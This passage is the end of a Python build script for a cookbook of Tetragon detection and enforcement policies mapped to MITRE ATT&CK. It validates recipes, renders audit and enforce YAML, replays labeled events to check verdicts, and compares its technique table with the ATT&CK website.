        if len(set(m["values"])) != len(m["values"]):
            problems.append(f"{where}: repeated match value")
    if mode == "enforce" and not (ir["namespace"] or ir["pod_labels"]):
        problems.append(f"{where}: enforcement without a namespace or pod label")
    text = header(r, mode, ir) + render(ir)
    res, shown = verify_text(text), check(text)
    if not (res.valid and res.lint_ok):
        problems.append(f"{where}: verifier says {shown['findings']}")
    if not ir_equal(res.ir, ir):
        problems.append(f"{where}: the YAML does not parse back to the IR")
    if not shown["replay"]:
        problems.append(f"{where}: the verifier's own replay is empty")
    problems += [f"{where}: {p}" for p in read_back_problems(ir, shown["readback"])]

    events = list(r["events"])
    if mode == "enforce":  # the same attack outside the scope must be left alone
        first = next(e for e in events if e["outcome"] == "hit")
        moved = dict(first["event"], namespace="staging", pod_labels={"app": "api"})
        events.append({**first, "event": moved, "outcome": "ok", "note": "the first event again, in a workload outside the policy's scope"})
    verdicts = simulate(yaml.safe_load(text), [e["event"] for e in events])
    want_hit = "block" if mode == "enforce" else "alert"
    rows = []
    for e, v in zip(events, verdicts):
        want = want_hit if e["outcome"] == "hit" else "none"
        if v != want:
            problems.append(f"{where}: {e['event']['t']} {e['event']['process']} {e['target']} gives {v}, labeled {want}")
        rows.append({"event": e["event"]["t"], "process": e["event"]["process"], "target": e["target"], "verdict": v,
                     "outcome": e["outcome"], "note": e["note"]})
    return {
        "file": f"{r['id']}.{mode}.yaml", "yaml": text, "namespace": ir["namespace"], "pod_labels": ir["pod_labels"],
        "action": ir["enforce_action"], "readback": shown["readback"], "layers": shown["layers"], "replay": rows,
    }, problems


def build() -> tuple[dict[str, Any], list[str]]:
    problems: list[str] = []
    out = []
    ids = [r["id"] for r in RECIPES]
    problems += [f"duplicate id {i}" for i in sorted({i for i in ids if ids.count(i) > 1})]
    for r in RECIPES:
        for t in r["techniques"]:
            if t not in ATTACK:
                problems.append(f"{r['id']}: {t} is not in the checked ATT&CK table")
        if r["tactic"] not in ATTACK[r["techniques"][0]][1]:
            problems.append(f"{r['id']}: {r['tactic']} is not a tactic of {r['techniques'][0]}")
        outcomes = [e["outcome"] for e in r["events"]]
        for kind in ("hit", "ok", "gap"):
            if kind not in outcomes:
                problems.append(f"{r['id']}: no {kind} event")
        if ("enforce" in r) == ("no_enforce" in r):
            problems.append(f"{r['id']}: needs either an enforcement note or the reason there is none")
        item = {k: r[k] for k in ("id", "title", "tactic", "techniques", "why", "misses", "false_positives", "tune", "trigger", "hook")}
        item["enforce_note" if "enforce" in r else "no_enforce_reason"] = r.get("enforce") or r["no_enforce"]
        item["variants"] = {}
        for mode in ("audit", "enforce") if "enforce" in r else ("audit",):
            item["variants"][mode], errs = build_variant(r, mode)
            problems += errs
        out.append(item)
    out.sort(key=lambda x: TACTICS.index(x["tactic"]))
    used = sorted({t for r in RECIPES for t in r["techniques"]})
    return {
        "tetragon": TETRAGON,
        "attack": {"version": ATTACK_VERSION, "checked": ATTACK_CHECKED, "techniques": {
            t: {"name": ATTACK[t][0], "tactics": list(ATTACK[t][1]), "url": attack_url(t)} for t in used}},
        "recipes": out,
    }, problems


def attack_url(t: str) -> str:
    return f"https://attack.mitre.org/techniques/{t.replace('.', '/')}/"


def files(data: dict[str, Any]) -> dict[Path, str]:
    """Every generated file and its text. The page keeps its own markup; only the data block is replaced."""
    out: dict[Path, str] = {}
    index = json.loads(json.dumps(data))
    for r in index["recipes"]:
        for v in r["variants"].values():
            out[OUT / v["file"]] = v.pop("yaml")
    out[OUT / "index.json"] = json.dumps(index, indent=1, ensure_ascii=False) + "\n"
    block = json.dumps(data, ensure_ascii=False, separators=(",", ":")).replace("</", "<\\/")
    page = PAGE.read_text(encoding="utf-8")
    new, n = re.subn(r'(<script type="application/json" id="cookbook">).*?(</script>)', lambda m: m[1] + block + m[2], page, flags=re.S)
    if n != 1:
        raise SystemExit(f"{PAGE} needs exactly one cookbook data block, found {n}")
    out[PAGE] = new
    return out


def check_attack() -> list[str]:
    """Differences between the table above and what attack.mitre.org serves now."""
    problems = []
    for t, (name, tactics) in ATTACK.items():
        req = urllib.request.Request(attack_url(t), headers={"User-Agent": "Mozilla/5.0"})
        with urllib.request.urlopen(req, timeout=60) as f:
            page = f.read().decode("utf-8")
        title = re.search(r"<title>(.*?)</title>", page, re.S)
        tac = re.search(r"Tactics?:\s*</span>(.*?)</div>", page, re.S)
        if not title or not tac:
            problems.append(f"{t}: no technique page (moved or revoked?)")
            continue
        got_name = re.split(r", (?:Sub-t|T)echnique ", html.unescape(title[1]))[0].strip()
        got_tactics = {x.strip() for x in re.sub(r"<.*?>", "", tac[1]).split(",")}
        if got_name != name or got_tactics != set(tactics):
            problems.append(f"{t}: site has {got_name!r} {sorted(got_tactics)}, table has {name!r} {sorted(tactics)}")
        version = re.search(r"\bv(\d+\.\d+)&#013;Website", page)
        if not version or version[1] != ATTACK_VERSION:
            problems.append(f"{t}: site version {version and version[1]}, table says {ATTACK_VERSION}")
        time.sleep(0.2)
    return problems


def main() -> int:
    ap = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("--check", action="store_true", help="fail if committed files are stale, write nothing")
    ap.add_argument("--check-attack", action="store_true", help="compare the ATT&CK table with the live site (network)")
    a = ap.parse_args()
    if a.check_attack:
        bad = check_attack()
        print("\n".join(bad) or f"{len(ATTACK)} techniques match attack.mitre.org (v{ATTACK_VERSION})")
        return int(bool(bad))
    data, problems = build()
    if problems:
        print("\n".join(problems))
        return 1
    want = files(data)
    existing = set(OUT.glob("*.yaml"))
    if a.check:
        stale = [p for p, text in want.items() if not p.exists() or p.read_text(encoding="utf-8") != text] + sorted(existing - set(want))
        print("\n".join(f"stale: {p.relative_to(ROOT)}" for p in stale) or "cookbook is up to date")
        return int(bool(stale))
    OUT.mkdir(exist_ok=True)
    for p in existing - set(want):
        p.unlink()
    for p, text in want.items():
        p.write_text(text, encoding="utf-8", newline="\n")
    variants = [v for r in data["recipes"] for v in r["variants"].values()]
    rows = [e for v in variants for e in v["replay"]]
    print(f"{len(data['recipes'])} recipes, {len(variants)} policies ({sum(v['action'] is not None for v in variants)} enforcing), "
          f"{len(data['attack']['techniques'])} techniques, {len(rows)} labeled events replayed ({sum(e['outcome'] == 'gap' for e in rows)} of them known gaps)")
    return 0


if __name__ == "__main__":
    sys.exit(main())
